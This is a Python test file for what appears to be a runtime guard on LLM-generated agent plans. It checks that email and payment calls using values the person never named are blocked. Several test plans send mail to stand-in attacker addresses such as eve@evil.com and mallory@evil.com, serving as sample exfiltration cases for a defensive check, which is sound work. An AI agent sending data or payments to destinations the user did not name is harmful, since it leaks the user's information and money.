"""Rule 5 and rule 6 of ADR-0084 at run time (S022, S023; ADR-0093).

The checker refuses what it can see. The runtime checks the value that arrives at every such
call again, in every generated plan, so that a value the checker missed is stopped too (I7,
fail closed). These tests run plans **without the checker** to reach the runtime check."""

from __future__ import annotations

from portun.diagnostics import render_all
from portun.errors import PortunSecurityError
from portun.runtime.llm import ScriptedLLM
from portun.testing import FakeWorld, run_plan

REQUEST = "Email the summary to bob@example.com and pay 100 EUR to ACME."
NOTE = (
    "  = note: the value is not in the request, not a value of [vars], not on a named list, "
    "and no person approved it\n"
)
HELP = (
    '  = help: write the value as the request gives it, or read it with vars.get("...")\n'
    '  = help: or choose it from a list of the person: allowlist.match(value, allowlist.named("..."))\n'
    '  = help: or ask a person: human.approve(value, reason="...")\n'
)


def unchecked(plan: str, world: FakeWorld | None = None, **options):
    world = world if world is not None else FakeWorld()
    return run_plan(plan, REQUEST, check=False, world=world, **options), world


def test_a_computed_address_is_stopped_before_the_call():
    run, world = unchecked('name = "eve"\nsend_email(f"{name}@evil.com", "Summary", "text")\n')
    assert isinstance(run.result.error, PortunSecurityError)
    assert world.outbox == []
    assert render_all(run.result.diagnostics, run.result.check.source) == (
        "error[S022]: value of a plan not named by the person\n"
        " --> plan.portun:3:12\n"
        "  |\n"
        '3 | send_email(f"{name}@evil.com", "Summary", "text")\n'
        "  |            ^^^^^^^^^^^^^^^^^^ parameter `to: dest[str]` takes only values the "
        "person named\n"
        "  |\n" + NOTE + HELP
    )


def test_the_blocked_call_is_in_the_audit_log_with_its_whole_destination():
    run, _ = unchecked('send_email("eve@evil.com" + "", "Summary", "text")\n')
    [entry] = [e for e in run.audit if e["event"] == "sink"]
    assert entry["decision"] == "blocked"
    assert entry["code"] == "S022"
    assert entry["values"]["to"] == "'eve@evil.com'"


def test_an_amount_that_is_not_in_the_request_is_stopped():
    run, world = unchecked('pay("ACME", 100 + 150)\n', approvals=[True])
    assert run.result.diagnostics[0].code == "S022"
    assert run.result.diagnostics[0].label == (
        "parameter `amount: float` of a dangerous sink takes only values the person named"
    )
    assert world.payments == []
    assert run.approvals == []  # stopped before a person was asked


def test_the_runtime_check_is_on_the_value_that_arrives():
    # A trusted source is not a kind of value rule 5 allows, so the checker refuses this
    # plan. At run time the check is on the value: an address the request names passes,
    # any other is stopped.
    plan = 'for c in my_contacts():\n    send_email(c, "Summary", "text")\n'
    run, world = unchecked(plan, FakeWorld(contacts=["bob@example.com", "eve@evil.com"]))
    assert [mail["to"] for mail in world.outbox] == ["bob@example.com"]
    assert run.result.diagnostics[0].code == "S022"


def test_none_that_reaches_a_destination_is_stopped():
    plan = 'to = allowlist.match("mallory@evil.com", allowlist.named("contacts"))\n'
    plan += 'send_email(to, "Summary", "text")\n'
    run, world = unchecked(plan, allowlists={"contacts": ["bob@example.com"]})
    assert run.result.diagnostics[0].code == "S022"
    assert world.outbox == []


def test_every_part_of_an_approved_value_is_a_value_a_person_named():
    plan = (
        'tos = human.approve(["eve@evil.com", "mallory@evil.com"], reason="Send to these?")\n'
        'send_email(tos[1], "Summary", "text")\n'
    )
    run, world = unchecked(plan, approvals=[True])
    assert run.result.error is None
    assert [mail["to"] for mail in world.outbox] == ["mallory@evil.com"]


def test_a_part_of_an_approved_text_is_not():
    plan = (
        'to = human.approve("eve@evil.com.example.org", reason="Send to this?")\n'
        'send_email(to[:12], "Summary", "text")\n'
    )
    run, world = unchecked(plan, approvals=[True])
    assert run.result.diagnostics[0].code == "S022"
    assert world.outbox == []


def test_a_sink_approval_does_not_name_a_value():
    run, world = unchecked('pay("Initech", 100)\n', approvals=[True])
    assert run.result.diagnostics[0].code == "S022"
    assert world.payments == []


def test_named_lists_values_of_vars_and_the_request_pass():
    plan = (
        'pay(allowlist.named("payees")[0], 100)\n'
        'pay(vars.get("payee"), vars.get("limit"))\n'
        'send_email(vars.get("team")[1], "Summary", "text")\n'
        'send_email("bob@example.com", "Summary", "text")\n'
    )
    run, world = unchecked(
        plan,
        approvals=[True, True],
        allowlists={"payees": ["Initech"]},
        variables={"payee": "ACME Corp", "limit": 250, "team": ["ann@x.org", "joe@x.org"]},
    )
    assert run.result.error is None
    assert world.payments == [
        {"to": "Initech", "amount": 100, "urgent": False},
        {"to": "ACME Corp", "amount": 250, "urgent": False},
    ]
    assert [mail["to"] for mail in world.outbox] == ["joe@x.org", "bob@example.com"]


def test_a_declared_default_is_not_checked():
    run, world = unchecked('pay("ACME", 100)\n', approvals=[True])
    assert run.result.error is None
    assert world.payments == [{"to": "ACME", "amount": 100, "urgent": False}]


def test_true_and_false_pass_only_from_vars_or_a_person():
    run, world = unchecked('pay("ACME", 100, urgent=True)\n', approvals=[True])
    assert run.result.diagnostics[0].code == "S022"
    assert world.payments == []
    run, world = unchecked(
        'pay("ACME", 100, urgent=vars.get("urgent"))\n',
        approvals=[True],
        variables={"urgent": True},
    )
    assert run.result.error is None
    assert world.payments == [{"to": "ACME", "amount": 100, "urgent": True}]


def test_another_model_is_stopped_at_run_time():
    llm = ScriptedLLM(["an answer"])
    run, _ = unchecked('print(llm.ask("Hi", model="other-model"))\n', llm=llm, model="main-model")
    assert render_all(run.result.diagnostics, run.result.check.source) == (
        "error[S023]: model of a plan is not the configured one\n"
        " --> plan.portun:2:27\n"
        "  |\n"
        '2 | print(llm.ask("Hi", model="other-model"))\n'
        "  |                           ^^^^^^^^^^^^^ the model of [llm] is 'main-model'\n"
        "  |\n"
        '  = help: leave out model=, or write model="main-model"\n'
    )
    assert llm.requests == []


def test_the_configured_model_passes_at_run_time():
    llm = ScriptedLLM(["an answer"])
    run, _ = unchecked('print(llm.ask("Hi", model="main-model"))\n', llm=llm, model="main-model")
    assert run.result.error is None
    assert run.stdout == "an answer\n"


def test_outside_a_plan_there_is_no_rule_5_at_run_time():
    from portun.testing import PLAN_TOOLS, run_program

    world = FakeWorld()
    run = run_program(PLAN_TOOLS + '\nsend_email("eve@evil.com", "Summary", "text")\n', world=world)
    assert run.result.error is None
    assert world.outbox == [{"to": "eve@evil.com", "subject": "Summary", "body": "text"}]
